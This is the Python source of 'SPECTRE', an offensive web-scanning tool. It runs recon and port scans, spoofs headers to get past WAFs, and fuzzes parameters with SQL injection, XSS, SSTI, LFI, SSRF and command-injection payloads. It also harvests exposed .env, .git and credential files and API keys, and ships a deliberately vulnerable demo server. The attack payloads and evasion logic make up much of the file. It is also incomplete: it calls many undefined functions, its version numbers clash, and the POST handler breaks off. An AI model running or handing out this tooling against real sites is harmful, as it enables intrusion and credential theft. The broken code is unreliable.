from datetime import timezone
#!/usr/bin/env python3
"""
SPECTRE — offensive security platform.
Author: Yusov.A
License: MIT
"""

import os
import sys
import re
import json
import time
import datetime
import random
import socket
import ssl
import base64
import hashlib
import argparse
import threading
import subprocess
import concurrent.futures 
import http.server
import socketserver
import threading
from collections import defaultdict
from datetime import datetime, timezone
from urllib.parse import urlparse, urljoin, parse_qs, urlencode, quote
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field, asdict
from typing import Optional

import requests
import urllib3
import aiohttp
import asyncio
from bs4 import BeautifulSoup
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn
from rich.syntax import Syntax
from rich.markdown import Markdown
from rich.layout import Layout
from rich.live import Live
from rich import box
import pyfiglet
from cryptography.fernet import Fernet
import http.server as _hs
import socketserver as _ss
import threading as _th
import urllib.parse as _up

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

console = Console()
VERSION = "1.0.0"

def _fmt_date(dt=None) -> str:
    from datetime import datetime, timezone
    if dt is None:
        dt = datetime.now(timezone.utc)
    return dt.strftime("%d.%m.%Y %H:%M:%S UTC")
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_5) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
]

# Баннер и интерфейс

def banner():
    art = r"""
   ███████╗██████╗ ███████╗ ██████╗████████╗██████╗ ███████╗   ██╗   ██╗██████╗
   ██╔════╝██╔══██╗██╔════╝██╔════╝╚══██╔══╝██╔══██╗██╔════╝   ██║   ██║╚════██╗
   ███████╗██████╔╝█████╗  ██║        ██║   ██████╔╝█████╗     ██║   ██║ █████╔╝
   ╚════██║██╔═══╝ ██╔══╝  ██║        ██║   ██╔══██╗██╔══╝     ╚██╗ ██╔╝ ╚═══██╗
   ███████║██║     ███████╗╚██████╗   ██║   ██║  ██║███████╗    ╚████╔╝ ██████╔╝
   ╚══════╝╚═╝     ╚══════╝ ╚═════╝   ╚═╝   ╚═╝  ╚═╝╚══════╝     ╚═══╝  ╚═════╝
"""
    console.print(f"[bold red]{art}[/bold red]")
    console.print("[dim]offensive security platform[/dim]  [bold red]v3.0.0[/bold red]\n")

    
def section(title: str):
    width = len(title) + 2
    console.print(f"[red]+{'-' * width}+[/red]")
    console.print(f"[red]|[/red]{title.center(width)}[red]|[/red]")
    console.print(f"[red]+{'-' * width}+[/red]")
    console.print()
    
def log_ok(msg):    console.print(f"[green][+][/green] {msg}")
def log_info(msg):  console.print(f"[cyan][*][/cyan] {msg}")
def log_warn(msg):  console.print(f"[yellow][!][/yellow] {msg}")
def log_fail(msg):  console.print(f"[red][-][/red] {msg}")
def log_hit(msg):   console.print(f"[bold magenta][HIT][/bold magenta] {msg}")

def save_results(target: str, data: dict):
    os.makedirs("spectre_out", exist_ok=True)
    safe = re.sub(r"[^\w\-.]", "_", target)
    path = f"spectre_out/{safe}_{int(time.time())}.json"
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2, ensure_ascii=False)
    log_ok(f"результаты сохранены: {path}")
    return path
    
 # HTTP-клиент с обходом WAF
 
@dataclass
class Target:
    url: str
    host: str = ""
    scheme: str = ""
    session: requests.Session = field(default_factory=requests.Session)
    waf: Optional[str] = None

    def __post_init__(self):
        p = urlparse(self.url if "://" in self.url else "http://" + self.url)
        self.host = p.netloc
        self.scheme = p.scheme
        self.session.headers.update({
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "*/*",
            "Connection": "keep-alive",
        })
        self.session.verify = False

    def get(self, path="", params=None, timeout=15):
        url = urljoin(f"{self.scheme}://{self.host}", path)
        try:
            return self.session.get(url, params=params, timeout=timeout,
                                    allow_redirects=True)
        except requests.RequestException:
            return None

    def post(self, path="", data=None, json_data=None, timeout=15):
        url = urljoin(f"{self.scheme}://{self.host}", path)
        try:
            return self.session.post(url, data=data, json=json_data,
                                     timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            return None


WAF_SIGNATURES = {
    "Cloudflare":    ["cloudflare", "cf-ray", "__cfduid"],
    "Akamai":        ["akamai", "akamai-grn"],
    "AWS WAF":       ["awselb", "x-amz-cf-id"],
    "Sucuri":        ["x-sucuri-id", "sucuri"],
    "Incapsula":     ["incap_ses", "visid_incap"],
    "F5 BIG-IP":     ["bigipserver", "x-wa-info"],
    "ModSecurity":   ["mod_security", "modsecurity"],
    "Barracuda":     ["barra_counter_session"],
}

def detect_waf(target: Target) -> Optional[str]:
    r = target.get("/")
    if not r:
        return None
    blob = str(r.headers).lower() + r.text[:2000].lower()
    for waf, sigs in WAF_SIGNATURES.items():
        if any(s.lower() in blob for s in sigs):
            return waf
    return None

def waf_evasion_headers():
    return {
        "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}."
                           f"{random.randint(1,255)}.{random.randint(1,255)}",
        "X-Originating-IP": "127.0.0.1",
        "X-Remote-IP": "127.0.0.1",
        "X-Client-IP": "127.0.0.1",
        "X-Real-IP": "127.0.0.1",
        "User-Agent": random.choice(USER_AGENTS),
    }

def mutate_payload(payload: str) -> list[str]:
    variants = {payload}
    variants.add(payload.replace(" ", "/**/"))
    variants.add(payload.replace(" ", "%09"))
    variants.add(payload.replace("SLEEP", "sLeEp"))
    variants.add(payload.replace("UNION", "uNiOn"))
    variants.add(payload.replace("SELECT", "sElEcT"))
    variants.add(quote(payload))
    return list(variants)
    
# OSINT-модуль

def osint_whois(target: Target) -> dict:
    section("OSINT — WHOIS")
    try:
        import whois
        w = whois.whois(target.host)
        data = {
            "domain": str(w.domain) if w.domain else None,
            "registrar": w.registrar,
            "creation": str(w.creation_date),
            "expiration": str(w.expiration_date),
            "name_servers": w.name_servers,
            "emails": w.emails,
        }
        for k, v in data.items():
            if v:
                log_info(f"{k}: {v}")
        return data
    except Exception as e:
        log_warn(f"whois недоступен: {e}")
        return {}

def osint_dns(target: Target) -> dict:
    section("OSINT — DNS")
    out = {}
    try:
        import dns.resolver
        for rtype in ["A", "AAAA", "MX", "TXT", "NS", "CNAME"]:
            try:
                answers = dns.resolver.resolve(target.host, rtype, lifetime=5)
                values = [str(r) for r in answers]
                out[rtype] = values
                log_info(f"{rtype}: {', '.join(values)}")
            except Exception:
                pass
    except ImportError:
        log_warn("dnspython не установлен")
    return out

def osint_headers(target: Target) -> dict:
    section("OSINT — HTTP-заголовки")
    r = target.get("/")
    if not r:
        log_fail("сервер не ответил")
        return {}
    for k, v in r.headers.items():
        log_info(f"{k}: {v}")
    return dict(r.headers)

def osint_robots(target: Target) -> list[str]:
    section("OSINT — robots.txt / sitemap")
    paths = []
    for p in ["/robots.txt", "/sitemap.xml", "/.well-known/security.txt"]:
        r = target.get(p)
        if r and r.status_code == 200 and len(r.text) > 10:
            log_hit(f"найден {p} ({len(r.text)} байт)")
            if p == "/robots.txt":
                for line in r.text.splitlines():
                    if line.lower().startswith("disallow:"):
                        path = line.split(":", 1)[1].strip()
                        if path and path != "/":
                            paths.append(path)
    return paths

def osint_tech(target: Target) -> dict:
    section("OSINT — технологии")
    techs = {}
    r = target.get("/")
    if not r:
        return techs
    body = r.text.lower()
    headers = str(r.headers).lower()

    fingerprints = {
        "WordPress": ["wp-content", "wp-includes", "wordpress"],
        "Joomla": ["joomla", "/components/com_"],
        "Drupal": ["drupal", "sites/default/files"],
        "React": ["react", "_reactroot"],
        "Angular": ["ng-version", "angular"],
        "Vue.js": ["vue.js", "v-model", "__vue__"],
        "jQuery": ["jquery"],
        "Bootstrap": ["bootstrap"],
        "Nginx": ["nginx"],
        "Apache": ["apache"],
        "IIS": ["iis", "microsoft-iis"],
        "PHP": ["phpsessid", "x-powered-by: php"],
        "Node.js": ["express", "x-powered-by: express"],
        "Django": ["csrftoken", "django"],
        "Flask": ["werkzeug", "flask"],
    }
    for name, sigs in fingerprints.items():
        if any(s in body or s in headers for s in sigs):
            techs[name] = True
            log_hit(f"обнаружено: {name}")
    return techs
    
# Порт-сканер

COMMON_PORTS = [
    21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995,
    1433, 1521, 2049, 3000, 3306, 3389, 5432, 5900, 6379, 8000, 8080,
    8081, 8443, 8888, 9000, 9090, 9091, 9200, 27017,
]

def scan_port(host: str, port: int, timeout: float = 1.0) -> Optional[int]:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return port
    except (socket.timeout, ConnectionRefusedError, OSError):
        return None

def port_scan(target: Target, ports=None, threads=100) -> list[int]:
    section("PORT SCAN")
    ports = ports or COMMON_PORTS
    open_ports = []
    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}"),
                  BarColumn(), TextColumn("{task.completed}/{task.total}")) as prog:
        task = prog.add_task("сканирую порты", total=len(ports))
        with ThreadPoolExecutor(max_workers=threads) as ex:
            futures = {ex.submit(scan_port, target.host, p): p for p in ports}
            for f in as_completed(futures):
                port = f.result()
                if port:
                    open_ports.append(port)
                    prog.console.print(f"[green][OPEN][/green] {port}")
                prog.advance(task)
    return sorted(open_ports)
    
# Кроллинг

def crawl(target: Target, start="/", depth=2, max_pages=50) -> set[str]:
    section("CRAWL")
    seen = set()
    queue = [(start, 0)]
    base = f"{target.scheme}://{target.host}"

    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}")) as prog:
        task = prog.add_task("кролинг", total=None)
        while queue and len(seen) < max_pages:
            path, d = queue.pop(0)
            if path in seen or d > depth:
                continue
            r = target.get(path)
            if not r or r.status_code >= 400:
                continue
            seen.add(path)
            prog.console.print(f"[dim]→ {path} ({r.status_code})[/dim]")
            if "text/html" not in r.headers.get("Content-Type", ""):
                continue
            soup = BeautifulSoup(r.text, "html.parser")
            for a in soup.find_all("a", href=True):
                href = a["href"].split("#")[0]
                if not href or href.startswith(("mailto:", "javascript:", "tel:")):
                    continue
                full = urljoin(base + path, href)
                if full.startswith(base):
                    parsed_full = urlparse(full)
                    p_with_query = parsed_full.path
                    if parsed_full.query:
                        p_with_query += "?" + parsed_full.query
                    if p_with_query not in seen and parsed_full.path not in seen:
                        queue.append((p_with_query, d + 1))
    log_ok(f"обойдено {len(seen)} страниц")
    return seen

def extract_params(target: Target, paths: set[str]) -> dict[str, list[str]]:
    section("PARAM EXTRACTION")
    found = {}
    for p in paths:
        parsed = urlparse(p)
        if parsed.query:
            found[parsed.path] = list(parse_qs(parsed.query).keys())
            continue
        r = target.get(p)
        if r and "text/html" in r.headers.get("Content-Type", ""):
            soup = BeautifulSoup(r.text, "html.parser")
            for form in soup.find_all("form"):
                action = form.get("action", p)
                inputs = [i.get("name") for i in form.find_all(["input", "textarea", "select"])
                          if i.get("name")]
                if inputs:
                    found[action] = inputs
            for a in soup.find_all("a", href=True):
                href = a["href"]
                if "?" in href:
                    ap = urlparse(href)
                    qs = parse_qs(ap.query)
                    if qs and ap.path not in found:
                        found[ap.path] = list(qs.keys())
    for path, params in found.items():
        log_hit(f"{path} → {params}")
    return found
    
# Фаззер ядра

SQLI_PAYLOADS = {
    "time":  ["' OR SLEEP(3)-- -", "1' AND SLEEP(3)-- -", "\" OR SLEEP(3)-- -",
              "' WAITFOR DELAY '0:0:3'-- -", "1' AND pg_sleep(3)-- -"],
    "error": ["'", "\"", "' OR '1'='1", "') OR ('1'='1", "1 AND 1=1",
              "1' AND extractvalue(1,concat(0x7e,version()))-- -"],
    "union": ["' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -",
              "' UNION SELECT 1,2,3-- -"],
}
XSS_PAYLOADS = [
    "<script>alert(1)</script>", "\"><svg/onload=alert(1)>",
    "'><img src=x onerror=alert(1)>", "javascript:alert(1)",
    "<body onload=alert(1)>",
]
SSTI_PAYLOADS = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "*{7*7}"]
LFI_PAYLOADS  = ["../../../../etc/passwd", "....//....//etc/passwd",
                 "..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd%00",
                 "../../../../windows/win.ini"]
SSRF_PAYLOADS = ["http://127.0.0.1:80", "http://localhost:22",
                 "file:///etc/passwd", "http://169.254.169.254/latest/meta-data/"]
CMD_PAYLOADS  = ["; id", "| id", "&& id", "`id`", "$(id)"]

DB_ERR_SIG = ["sql syntax", "mysql_fetch", "ora-", "postgresql", "sqlite",
              "unclosed quotation", "microsoft ole db"]
LFI_SIG    = ["root:x:0:0", "/bin/bash", "daemon:x:", "[extensions]"]
CMD_SIG    = ["uid=", "gid=", "groups="]
SSRF_SIG   = ["ami-id", "instance-id", "root:x:"]

def test_payload(target: Target, url_path: str, param: str, payload: str,
                 sig_type: str) -> Optional[dict]:
    url_path = urlparse(url_path).path
    variants = mutate_payload(payload)
    for v in variants:
        headers = waf_evasion_headers()
        try:
            t0 = time.time()
            r = target.session.get(
                urljoin(f"{target.scheme}://{target.host}", url_path),
                params={param: v}, headers=headers, timeout=10, verify=False
            )
            dt = time.time() - t0
        except requests.RequestException:
            continue

        body = r.text.lower()

        if sig_type == "time" and dt >= 3:
            return {"type": "SQLi (time)", "payload": v, "evidence": f"{dt:.2f}s"}
        if sig_type == "error" and any(s in body for s in DB_ERR_SIG):
            return {"type": "SQLi (error)", "payload": v, "evidence": "db error"}
        if sig_type == "union" and any(s in body for s in DB_ERR_SIG):
            return {"type": "SQLi (union)", "payload": v, "evidence": "union reflected"}
        if sig_type == "xss" and payload in r.text:
            return {"type": "XSS", "payload": v, "evidence": "reflected"}
        if sig_type == "ssti":
            try:
                import urllib.parse as _up
                variants_check = {
                    v, _up.unquote(v), _up.quote(v),
                    v.replace("/**/", ""), v.replace("%20", " "),
                }
                if any(x in r.text for x in variants_check if x):
                    continue
                r2 = target.session.get(
                    urljoin(f"{target.scheme}://{target.host}", url_path),
                    params={param: v.replace("7*7", "7*8")},
                    headers=headers, timeout=10, verify=False
                )
                r2_body = r2.text if r2 else ""
                reflected_anywhere = (
                    any(x in r2_body for x in variants_check if x)
                    or any(x.replace("7*7", "7*8") in r2_body for x in variants_check if x)
                )
                if ("49" in r.text and "56" in r2_body
                        and "56" not in r.text
                        and not reflected_anywhere):
                    return {"type": "SSTI", "payload": v,
                            "evidence": "7*7=49, 7*8=56, payload не отражён"}
            except Exception:
                pass
        if sig_type == "lfi" and any(s in r.text for s in LFI_SIG):
            return {"type": "LFI", "payload": v, "evidence": "passwd"}
        if sig_type == "cmd" and any(s in r.text for s in CMD_SIG):
            return {"type": "CMD inj", "payload": v, "evidence": "command executed"}
        if sig_type == "ssrf" and any(s in r.text.lower() for s in SSRF_SIG):
            return {"type": "SSRF", "payload": v, "evidence": "internal resource"}
    return None

def fuzz(target: Target, params_map: dict[str, list[str]]) -> list[dict]:
    section("FUZZ")
    findings = []
    jobs = [
        ("time",  SQLI_PAYLOADS["time"]),
        ("error", SQLI_PAYLOADS["error"]),
        ("union", SQLI_PAYLOADS["union"]),
        ("xss",   XSS_PAYLOADS),
        ("ssti",  SSTI_PAYLOADS),
        ("lfi",   LFI_PAYLOADS),
        ("cmd",   CMD_PAYLOADS),
        ("ssrf",  SSRF_PAYLOADS),
    ]
    total = sum(len(params) for params in params_map.values()) * sum(
        len(payloads) for _, payloads in jobs)
    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}"),
                  BarColumn(), TextColumn("{task.completed}/{task.total}")) as prog:
        task = prog.add_task("фаззинг", total=total)
        for path, params in params_map.items():
            for param in params:
                for stype, payloads in jobs:
                    for p in payloads:
                        res = test_payload(target, path, param, p, stype)
                        if res:
                            res.update({"path": path, "param": param})
                            findings.append(res)
                            log_hit(f"{res['type']} @ {path}?{param} → {p}")
                        prog.advance(task)
    return findings
    
# Поиск чувствительных файлов

SENSITIVE_PATHS = [
    "/.git/config", "/.git/HEAD", "/.env", "/.env.local", "/.aws/credentials",
    "/config.php", "/config.json", "/backup.zip", "/backup.tar.gz",
    "/database.sql", "/dump.sql", "/phpinfo.php", "/server-status",
    "/.htaccess", "/.htpasswd", "/web.config", "/app.config",
    "/wp-config.php.bak", "/wp-config.php~", "/admin/", "/administrator/",
    "/api/v1/", "/api/docs", "/swagger.json", "/openapi.json",
    "/actuator/env", "/actuator/health", "/console/", "/debug/",
]

def scan_sensitive(target: Target) -> list[dict]:
    section("SENSITIVE FILES")
    found = []
    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}"),
                  BarColumn(), TextColumn("{task.completed}/{task.total}")) as prog:
        task = prog.add_task("чек", total=len(SENSITIVE_PATHS))
        for path in SENSITIVE_PATHS:
            r = target.get(path, timeout=8)
            if r and r.status_code in (200, 401, 403) and len(r.content) > 20:
                entry = {"path": path, "status": r.status_code, "size": len(r.content)}
                found.append(entry)
                log_hit(f"{path} [{r.status_code}] {len(r.content)}b")
                if any(x in path for x in (".env", "config", "credential", ".git", "secret")):
                    for name, pat in KEY_PATTERNS.items():
                        for m in re.finditer(pat, r.text):
                            log_hit(f"{name} в {path}: {m.group(0)[:40]}")
                            found.append({"path": path, "status": "SECRET",
                                          "size": len(m.group(0)),
                                          "secret_type": name,
                                          "secret_value": m.group(0)[:60]})
            prog.advance(task)
    return found
    
# API key hunter

KEY_PATTERNS = {
    "AWS Access Key":  r"AKIA[0-9A-Z]{16}",
    "AWS Secret":      r"aws(.{0,20})?['\"][0-9a-zA-Z/+]{40}['\"]",
    "Google API":      r"AIza[0-9A-Za-z\-_]{35}",
    "GitHub Token":    r"gh[pousr]_[A-Za-z0-9_]{36,}",
    "Slack Token":     r"xox[baprs]-[0-9a-zA-Z]{10,48}",
    "Stripe Key":      r"sk_live_[0-9a-zA-Z]{24}",
    "JWT":             r"eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+",
    "Private Key":     r"-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY-----",
    "Telegram Bot":    r"[0-9]{8,10}:[A-Za-z0-9_\-]{35}",
    "Discord Token":   r"[MN][A-Za-z\d]{23}\.[\w-]{6}\.[\w-]{27}",
}

def hunt_keys(target: Target, paths: set[str]) -> list[dict]:
    section("SECRET HUNTER")
    found = []
    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}")) as prog:
        task = prog.add_task("поиск секретов", total=len(paths))
        for p in paths:
            r = target.get(p, timeout=8)
            if not r or r.status_code >= 400:
                prog.advance(task)
                continue
            for name, pat in KEY_PATTERNS.items():
                for m in re.finditer(pat, r.text):
                    hit = {"type": name, "path": p, "match": m.group(0)[:60]}
                    found.append(hit)
                    log_hit(f"{name} @ {p}: {m.group(0)[:40]}")
            prog.advance(task)
    return found
    
# CVE-сканер по версиям
 
VERSION_CVE_HINTS = {
    "WordPress": {
        "6.0": ["CVE-2023-2745"],
        "5.8": ["CVE-2021-39200"],
        "5.0": ["CVE-2019-8942"],
    },
    "jQuery": {
        "1.": ["CVE-2019-11358", "CVE-2020-11022"],
        "2.": ["CVE-2019-11358"],
    },
    "Apache": {
        "2.4.49": ["CVE-2021-41773"],
        "2.4.50": ["CVE-2021-42013"],
    },
    "Log4j": {
        "2.": ["CVE-2021-44228"],
    },
}

def cve_scan(target: Target) -> list[dict]:
    section("CVE HINT SCAN")
    hits = []
    r = target.get("/")
    if not r:
        return hits
    blob = r.text + str(r.headers)
    for product, versions in VERSION_CVE_HINTS.items():
        if product.lower() in blob.lower():
            m = re.search(rf"{product}[^0-9]*([0-9]+\.[0-9]+(?:\.[0-9]+)?)",
                          blob, re.IGNORECASE)
            if m:
                ver = m.group(1)
                for vmask, cves in versions.items():
                    if ver.startswith(vmask):
                        for cve in cves:
                            hit = {"product": product, "version": ver, "cve": cve}
                            hits.append(hit)
                            log_hit(f"{product} {ver} → {cve}")
    return hits
    
# Крипто-утилиты

def crypto_utils():
    section("CRYPTO UTILS")
    text = console.input("[cyan]строка для обработки:[/cyan] ").strip()
    console.print(f"[green]md5:[/green]    {hashlib.md5(text.encode()).hexdigest()}")
    console.print(f"[green]sha1:[/green]   {hashlib.sha1(text.encode()).hexdigest()}")
    console.print(f"[green]sha256:[/green] {hashlib.sha256(text.encode()).hexdigest()}")
    console.print(f"[green]sha512:[/green] {hashlib.sha512(text.encode()).hexdigest()}")
    try:
        b64 = base64.b64encode(text.encode()).decode()
        console.print(f"[green]b64:[/green]    {b64}")
        console.print(f"[green]b64-dec:[/green] {base64.b64decode(text).decode(errors='ignore')}")
    except Exception:
        pass
    key = Fernet.generate_key()
    f = Fernet(key)
    enc = f.encrypt(text.encode())
    console.print(f"[green]fernet key:[/green] {key.decode()}")
    console.print(f"[green]fernet:[/green] {enc.decode()}")
    
# Отчет

REPORT_TEMPLATE = """# SPECTRE Report — {target}

**Дата:** {date}
**Версия:** {version}

## Summary

- Открытых портов: {ports}
- Уязвимостей: {vulns}
- Секретов: {secrets}
- Чувствительных файлов: {files}

## Технологии

{tech}

## Открытые порты

{port_list}

## Уязвимости

{vuln_list}

## Секреты

{secret_list}

## Чувствительные файлы

{file_list}

## CVE hints

{cve_list}
"""

def generate_report(target: Target, data: dict) -> str:
    section("REPORT")
    os.makedirs("spectre_out", exist_ok=True)
    tech = "\n".join(f"- {k}" for k in data.get("technologies", {})) or "—"
    port_list = "\n".join(f"- {p}" for p in data.get("ports", [])) or "—"
    vuln_list = "\n".join(
        f"- **{v['type']}** `{v['path']}?{v['param']}` → `{v['payload'][:60]}` ({v['evidence']})"
        for v in data.get("findings", [])
    ) or "—"
    secret_list = "\n".join(
        f"- {s['type']} @ {s['path']}" for s in data.get("secrets", [])
    ) or "—"
    file_list = "\n".join(
        f"- {f['path']} [{f['status']}]" for f in data.get("files", [])
    ) or "—"
    cve_list = "\n".join(
        f"- {c['product']} {c['version']} → {c['cve']}" for c in data.get("cves", [])
    ) or "—"

    md = REPORT_TEMPLATE.format(
        target=target.url,
        date=_fmt_date(),
        version=VERSION,
        ports=len(data.get("ports", [])),
        vulns=len(data.get("findings", [])),
        secrets=len(data.get("secrets", [])),
        files=len(data.get("files", [])),
        tech=tech, port_list=port_list, vuln_list=vuln_list,
        secret_list=secret_list, file_list=file_list, cve_list=cve_list,
    )
    path = f"spectre_out/report_{int(time.time())}.md"
    with open(path, "w", encoding="utf-8") as f:
        f.write(md)
    log_ok(f"отчёт: {path}")
    return path
    
# Главный пайплайн и CLI

def full_scan(url: str,
              do_ports=True, do_fuzz=True, do_secrets=True,
              do_subs=True, do_js=True, do_jwt=True, do_graphql=True,
              do_dirb=True, do_methods=True, do_redirect=True,
              do_collab=False, do_blind=True, do_s3=True, do_ssrf=True):
    banner()
    target = Target(url)
    log_info(f"цель: {target.scheme}://{target.host}")

    result = {
        "target": target.url,
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "timestamp_human": _fmt_date(),
        "whois": {}, "dns": {}, "headers": {},
        "technologies": {}, "ports": [],
        "findings": [], "secrets": [], "files": [], "cves": [],
        "subdomains": {}, "js": {}, "jwt": [], "graphql": [],
        "dirb": [], "methods": [], "cors": {}, "redirects": [],
        "host_header": [], "s3": [], "ssrf": [], "collab": {},
        "jwt_secret": None,
    }

    collab = None
    if do_collab:
        collab = CollabServer()
        if not collab.start():
            collab = None

    waf = detect_waf(target)
    if waf:
        log_warn(f"WAF: {waf}")
        target.waf = waf
    else:
        log_ok("WAF не обнаружен")

    result["whois"]   = osint_whois(target)
    result["dns"]     = osint_dns(target)
    result["headers"] = osint_headers(target)
    result["technologies"] = osint_tech(target)
    osint_robots(target)

    if do_subs:
        result["subdomains"] = subdomain_enum(target)

    if do_ports:
        try: result["ports"] = port_scan(target)
        except Exception as e: log_fail(f"port scan: {e}")

    pages = crawl(target, "/", depth=2, max_pages=30)
    params_map = extract_params(target, pages)

    if do_js:     result["js"]      = extract_js_endpoints(target, pages)
    if do_jwt:    result["jwt"]     = jwt_scan(target)
    if do_graphql:result["graphql"] = graphql_scan(target)

    if do_fuzz and params_map:
        result["findings"] = fuzz(target, params_map)
        if do_blind:
            for path, params in params_map.items():
                for p in params:
                    hit = blind_sqli(target, path, p)
                    if hit:
                        result["findings"].append(hit)

    if do_jwt and result["jwt"]:
        for j in result["jwt"]:
            sec = jwt_bruteforce(j["token"] + ("=" * (4 - len(j["token"]) % 4)))
            if sec:
                result["jwt_secret"] = sec
                break

    if do_secrets:
        result["secrets"] = hunt_keys(target, pages)
        result["files"]   = scan_sensitive(target) + dir_bruteforce(target)
        for f in result["files"]:
            if f.get("status") == "SECRET":
                result["secrets"].append({
                    "type": f.get("secret_type", "unknown"),
                    "path": f.get("path", ""),
                    "match": f.get("secret_value", ""),
                })

    if do_methods:
        result["methods"] = method_fuzz(target)
        result["cors"]    = cors_check(target)

    if do_redirect:
        result["redirects"]   = open_redirect_scan(target, pages)
        result["host_header"] = host_header_injection(target)

    if do_ssrf:
        result["ssrf"] = ssrf_metadata_scan(target, pages)

    if do_s3:
        result["s3"] = s3_scan(target)

    result["cves"] = cve_scan(target)

    if collab:
        time.sleep(2)
        for tok in collab.tokens:
            h = collab.hits_for(tok)
            if h:
                result["collab"][tok] = h
        collab.stop()

    save_results(target.url, result)
    generate_report(target, result)
    generate_html_report(target, result)

    section("FINAL SUMMARY v3")
    rows = [
        ("Поддомены",     len(result["subdomains"])),
        ("Порты",         len(result["ports"])),
        ("Технологии",    len(result["technologies"])),
        ("JS endpoints",  len(result["js"].get("endpoints", []))),
        ("JWT",           len(result["jwt"])),
        ("JWT secret",    1 if result["jwt_secret"] else 0),
        ("GraphQL",       len(result["graphql"])),
        ("Уязвимости",    len(result["findings"])),
        ("Секреты",       len(result["secrets"])),
        ("Файлы",         len(result["files"])),
        ("Методы",        len(result["methods"])),
        ("Open redirect", len(result["redirects"])),
        ("Host header",   len(result["host_header"])),
        ("SSRF",          len(result["ssrf"])),
        ("S3 buckets",    len(result["s3"])),
        ("CVE hints",     len(result["cves"])),
    ]
    name_w = max(len("Модуль"), max(len(r[0]) for r in rows))
    val_w = max(len("Находок"), max(len(str(r[1])) for r in rows))
    console.print(f"[red]┏{'━' * (name_w + 2)}┳{'━' * (val_w + 2)}┓[/red]")
    console.print(f"[red]┃[/red] {'Модуль'.ljust(name_w)} [red]┃[/red] {'Находок'.rjust(val_w)} [red]┃[/red]")
    console.print(f"[red]┣{'━' * (name_w + 2)}╋{'━' * (val_w + 2)}┫[/red]")
    for name, n in rows:
        color = "green" if n == 0 else ("yellow" if n < 5 else "red")
        console.print(f"[red]┃[/red] {name.ljust(name_w)} [red]┃[/red] [{color}]{str(n).rjust(val_w)}[/{color}] [red]┃[/red]")
    console.print(f"[red]┗{'━' * (name_w + 2)}┻{'━' * (val_w + 2)}┛[/red]")

# DEMO MODE — встроенный уязвимый стенд

_DEMO_HTML = """<!DOCTYPE html>
<html><head><title>Demo Shop</title></head><body>
<h1>Demo Shop</h1>
<form action="/search" method="get">
  <input name="q" placeholder="search">
  <button>Search</button>
</form>
<form action="/login" method="post">
  <input name="username"><input name="password" type="password">
  <button>Login</button>
</form>
<a href="/product?id=1">Product 1</a>
<a href="/product?id=2">Product 2</a>
<a href="/file?name=about.txt">About</a>
<a href="/api/user?name=admin">API</a>
<a href="/redirect?url=/">Redirect</a>
</body></html>"""

class _DemoHandler(_hs.BaseHTTPRequestHandler):
    def _send(self, code, body, ctype="text/html"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Server", "DemoShop/1.0 (Apache/2.4.49)")
        self.send_header("X-Powered-By", "PHP/7.4.3")
        self.end_headers()
        self.wfile.write(body.encode() if isinstance(body, str) else body)

    def do_GET(self):
        p = _up.urlparse(self.path)
        q = _up.parse_qs(p.query)
        # SQLi (time-based + error)
        if p.path == "/product":
            pid = q.get("id", ["1"])[0]
            if "SLEEP" in pid.upper() or "PG_SLEEP" in pid.upper():
                import time as _t; _t.sleep(3)
            if "'" in pid:
                return self._send(500, "SQL syntax error near '" + pid + "'")
            return self._send(200, "<html><body>Product #" + pid + "</body></html>")
        # XSS reflected
        if p.path == "/search":
            qq = q.get("q", [""])[0]
            return self._send(200, "<html><body>Search: " + qq + "</body></html>")
        # SSTI
        if p.path == "/api/user":
            name = q.get("name", ["guest"])[0]
            if "{{" in name and "}}" in name:
                import re as _re
                m = _re.search(r"\{\{(\d+)\*(\d+)\}\}", name)
                if m:
                    name = str(int(m.group(1)) * int(m.group(2)))
            return self._send(200, '{"user":"' + name + '"}', "application/json")
        # LFI
        if p.path == "/file":
            fn = q.get("name", ["about.txt"])[0]
            if ".." in fn or "etc/passwd" in fn:
                return self._send(200, "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")
            return self._send(200, "File: " + fn)
        # open redirect
        if p.path == "/redirect":
            to = q.get("url", ["/"])[0]
            self.send_response(302)
            self.send_header("Location", to)
            self.end_headers()
            return
        # .env leak
        if p.path == "/.env":
            return self._send(200, "DB_HOST=localhost\nDB_USER=root\nDB_PASS=supersecret\nAWS_KEY=AKIAIOSFODNN7EXAMPLE\n")
        # /admin
        if p.path == "/admin":
            return self._send(200, "<html><body>Admin panel</body></html>")
        # /login (form)
        if p.path == "/login":
            return self._send(200, "<html><body><form action='/login' method='post'><input name='username'><input name='password'></form></body></html>")
        if p.path == "/" or p.path == "":
            return self._send(200, _DEMO_HTML)
        # всё остальное — 404, чтобы dirb не шумел
        return self._send(404, "not found")

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        q = _up.parse_qs(body)
